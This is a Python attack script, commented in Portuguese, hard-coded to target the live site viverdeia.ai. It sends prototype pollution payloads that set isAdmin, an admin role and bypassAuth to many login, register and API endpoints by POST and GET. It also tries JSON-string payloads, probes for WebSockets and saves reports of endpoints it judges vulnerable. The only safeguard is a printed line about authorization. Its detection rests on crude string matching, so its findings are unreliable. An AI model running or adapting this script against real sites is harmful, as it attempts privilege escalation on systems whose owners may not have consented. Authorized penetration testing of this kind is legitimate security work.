#!/usr/bin/env python3
"""
Teste Real de Prototype Pollution no site viverdeia.ai
Testa se o site é vulnerável a Prototype Pollution através de endpoints reais
"""

import requests
import json
import time
from datetime import datetime
from typing import Dict, List, Optional

class PrototypePollutionTester:
    """Testa Prototype Pollution em endpoints reais"""
    
    def __init__(self, base_url: str):
        self.base_url = base_url.rstrip('/')
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Content-Type': 'application/json',
            'Accept': 'application/json'
        })
        self.results = []
    
    def log_result(self, endpoint: str, payload: dict, success: bool, response_data: dict = None):
        """Registra resultado do teste"""
        result = {
            "endpoint": endpoint,
            "payload": payload,
            "success": success,
            "response": response_data,
            "timestamp": datetime.now().isoformat()
        }
        self.results.append(result)
        
        status = "✅ VULNERÁVEL" if success else "❌ Não vulnerável"
        print(f"\n{'='*70}")
        print(f"{status} - {endpoint}")
        print(f"{'='*70}")
        print(f"Payload: {json.dumps(payload, indent=2)}")
        if response_data:
            print(f"Resposta: {json.dumps(response_data, indent=2)[:500]}...")
        print(f"{'='*70}\n")
    
    def test_endpoint(self, endpoint: str, method: str = "POST", payload: dict = None):
        """Testa um endpoint específico"""
        url = f"{self.base_url}{endpoint}"
        
        try:
            if method.upper() == "POST":
                response = self.session.post(url, json=payload, timeout=10)
            elif method.upper() == "PUT":
                response = self.session.put(url, json=payload, timeout=10)
            elif method.upper() == "PATCH":
                response = self.session.patch(url, json=payload, timeout=10)
            else:
                # GET com parâmetros
                params = payload
                response = self.session.get(url, params=params, timeout=10)
            
            response_data = {
                "status_code": response.status_code,
                "headers": dict(response.headers),
                "text": response.text[:1000]  # Primeiros 1000 caracteres
            }
            
            # Tentar parsear JSON
            try:
                response_data["json"] = response.json()
            except:
                pass
            
            return response_data
            
        except Exception as e:
            return {"error": str(e)}
    
    def test_prototype_pollution_payloads(self):
        """Testa vários payloads de Prototype Pollution"""
        print("\n" + "="*70)
        print("🔴 TESTANDO PROTOTYPE POLLUTION NO SITE")
        print("="*70)
        print(f"Alvo: {self.base_url}\n")
        
        # Payloads de Prototype Pollution
        payloads = [
            {
                "name": "Poluição básica via __proto__",
                "payload": {
                    "__proto__": {
                        "isAdmin": True,
                        "role": "admin",
                        "polluted": True
                    }
                }
            },
            {
                "name": "Poluição via constructor.prototype",
                "payload": {
                    "constructor": {
                        "prototype": {
                            "isAdmin": True,
                            "polluted": True
                        }
                    }
                }
            },
            {
                "name": "Poluição com métodos nativos",
                "payload": {
                    "__proto__": {
                        "toString": "malicious",
                        "valueOf": "malicious"
                    }
                }
            },
            {
                "name": "Poluição múltipla",
                "payload": {
                    "__proto__": {
                        "isAdmin": True,
                        "role": "admin",
                        "bypassAuth": True,
                        "exec": "malicious_code()"
                    },
                    "normalField": "value"
                }
            }
        ]
        
        # Endpoints comuns para testar
        endpoints = [
            "/api/auth/login",
            "/api/auth/register",
            "/api/user",
            "/api/users",
            "/api/data",
            "/api/submit",
            "/api/update",
            "/api/create",
            "/auth/login",
            "/auth/register",
            "/login",
            "/register",
            "/api",
            "/v1/api",
            "/api/v1",
            "/graphql",
            "/rest/api"
        ]
        
        vulnerable_endpoints = []
        
        for endpoint in endpoints:
            print(f"\n🔍 Testando endpoint: {endpoint}")
            print("-" * 70)
            
            for payload_info in payloads:
                payload = payload_info["payload"]
                print(f"\n📌 Testando: {payload_info['name']}")
                
                # Testar POST
                response = self.test_endpoint(endpoint, "POST", payload)
                
                if response and "error" not in response:
                    # Verificar se a resposta indica que o payload foi processado
                    # e se há evidências de poluição
                    
                    # Verificar se o JSON de resposta contém as propriedades poluídas
                    if "json" in response:
                        response_json = response["json"]
                        response_str = json.dumps(response_json)
                        
                        # Procurar evidências de poluição
                        if "isAdmin" in response_str or "polluted" in response_str:
                            print(f"  ⚠️  POSSÍVEL VULNERABILIDADE DETECTADA!")
                            print(f"  ⚠️  Propriedades poluídas encontradas na resposta")
                            self.log_result(endpoint, payload, True, response)
                            vulnerable_endpoints.append({
                                "endpoint": endpoint,
                                "payload": payload_info["name"],
                                "evidence": response_str[:200]
                            })
                            break  # Se encontrou vulnerabilidade, não precisa testar outros payloads
                    
                    # Verificar no texto da resposta
                    if "isAdmin" in response.get("text", "") or "polluted" in response.get("text", ""):
                        print(f"  ⚠️  POSSÍVEL VULNERABILIDADE DETECTADA!")
                        print(f"  ⚠️  Propriedades poluídas encontradas na resposta")
                        self.log_result(endpoint, payload, True, response)
                        vulnerable_endpoints.append({
                            "endpoint": endpoint,
                            "payload": payload_info["name"],
                            "evidence": response["text"][:200]
                        })
                        break
                
                time.sleep(0.5)  # Pausa entre requisições
            
            # Se não encontrou vulnerabilidade, testar com GET também
            if not any(v["endpoint"] == endpoint for v in vulnerable_endpoints):
                print(f"  Testando com GET...")
                # Converter payload para query params
                test_payload = {"__proto__[isAdmin]": "true"}
                response = self.test_endpoint(endpoint, "GET", test_payload)
        
        return vulnerable_endpoints
    
    def test_json_parse_endpoints(self):
        """Testa endpoints que podem usar JSON.parse sem validação"""
        print("\n" + "="*70)
        print("🔍 TESTANDO ENDPOINTS COM JSON.PARSE")
        print("="*70)
        
        # Payload específico para testar JSON.parse
        json_string_payloads = [
            '{"__proto__":{"isAdmin":true}}',
            '{"constructor":{"prototype":{"polluted":true}}}',
            '{"__proto__":{"toString":"malicious"}}'
        ]
        
        endpoints = [
            "/api/parse",
            "/api/decode",
            "/api/process",
            "/api/validate",
            "/api/transform"
        ]
        
        for endpoint in endpoints:
            for json_str in json_string_payloads:
                try:
                    # Tentar enviar como string JSON
                    payload = {"data": json_str, "json": json_str}
                    response = self.test_endpoint(endpoint, "POST", payload)
                    
                    if response and "isAdmin" in str(response):
                        print(f"  ⚠️  VULNERABILIDADE em {endpoint}!")
                        self.log_result(endpoint, {"json_string": json_str}, True, response)
                except:
                    pass
    
    def test_websocket_endpoints(self):
        """Testa se há endpoints WebSocket vulneráveis"""
        print("\n" + "="*70)
        print("🔍 VERIFICANDO ENDPOINTS WEBSOCKET")
        print("="*70)
        
        # Verificar se há endpoints WebSocket
        ws_endpoints = [
            "/ws",
            "/websocket",
            "/socket.io",
            "/realtime",
            "/ws/",
            "/socket"
        ]
        
        for endpoint in ws_endpoints:
            try:
                # Tentar fazer upgrade para WebSocket
                headers = {
                    "Upgrade": "websocket",
                    "Connection": "Upgrade",
                    "Sec-WebSocket-Key": "test",
                    "Sec-WebSocket-Version": "13"
                }
                response = self.session.get(f"{self.base_url}{endpoint}", headers=headers, timeout=5)
                
                if response.status_code == 101:  # Switching Protocols
                    print(f"  ✅ WebSocket encontrado em {endpoint}")
                    print(f"  ⚠️  WebSockets podem ser vulneráveis a Prototype Pollution")
            except:
                pass
    
    def generate_report(self, vulnerable_endpoints: List[Dict]):
        """Gera relatório final"""
        print("\n" + "="*70)
        print("📊 RELATÓRIO FINAL - PROTOTYPE POLLUTION")
        print("="*70)
        
        if vulnerable_endpoints:
            print(f"\n🔴 {len(vulnerable_endpoints)} ENDPOINT(S) VULNERÁVEL(IS) ENCONTRADO(S):\n")
            
            for i, vuln in enumerate(vulnerable_endpoints, 1):
                print(f"{i}. {vuln['endpoint']}")
                print(f"   Payload: {vuln['payload']}")
                print(f"   Evidência: {vuln['evidence'][:100]}...")
                print()
            
            # Salvar relatório
            report = {
                "target": self.base_url,
                "timestamp": datetime.now().isoformat(),
                "vulnerable_endpoints": vulnerable_endpoints,
                "all_results": self.results
            }
            
            filename = f"prototype_pollution_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
            with open(filename, 'w', encoding='utf-8') as f:
                json.dump(report, f, indent=2, ensure_ascii=False)
            
            print(f"✅ Relatório salvo em: {filename}")
            
            # Gerar relatório em texto
            txt_filename = filename.replace('.json', '.txt')
            with open(txt_filename, 'w', encoding='utf-8') as f:
                f.write("="*70 + "\n")
                f.write("RELATÓRIO DE PROTOTYPE POLLUTION\n")
                f.write("="*70 + "\n\n")
                f.write(f"Alvo: {self.base_url}\n")
                f.write(f"Data: {report['timestamp']}\n\n")
                f.write(f"Total de endpoints vulneráveis: {len(vulnerable_endpoints)}\n\n")
                
                for i, vuln in enumerate(vulnerable_endpoints, 1):
                    f.write(f"{i}. {vuln['endpoint']}\n")
                    f.write(f"   Payload: {vuln['payload']}\n")
                    f.write(f"   Evidência: {vuln['evidence']}\n\n")
            
            print(f"✅ Relatório texto salvo em: {txt_filename}")
            
        else:
            print("\n✅ Nenhum endpoint vulnerável encontrado nos testes realizados")
            print("   (Isso não garante que o site está seguro - testes mais profundos podem ser necessários)")
    
    def run_all_tests(self):
        """Executa todos os testes"""
        print("\n" + "🔴"*35)
        print("INICIANDO TESTE DE PROTOTYPE POLLUTION")
        print("🔴"*35)
        print(f"\n⚠️  AVISO: Testando apenas com autorização!")
        print(f"⚠️  Alvo: {self.base_url}\n")
        
        vulnerable = self.test_prototype_pollution_payloads()
        self.test_json_parse_endpoints()
        self.test_websocket_endpoints()
        
        self.generate_report(vulnerable)


def main():
    """Função principal"""
    base_url = "https://viverdeia.ai"
    
    print("="*70)
    print("🔴 TESTE DE PROTOTYPE POLLUTION")
    print("="*70)
    print(f"\nAlvo: {base_url}")
    print("⚠️  Certifique-se de ter autorização para testar este site!\n")
    
    tester = PrototypePollutionTester(base_url)
    tester.run_all_tests()


if __name__ == "__main__":
    main()

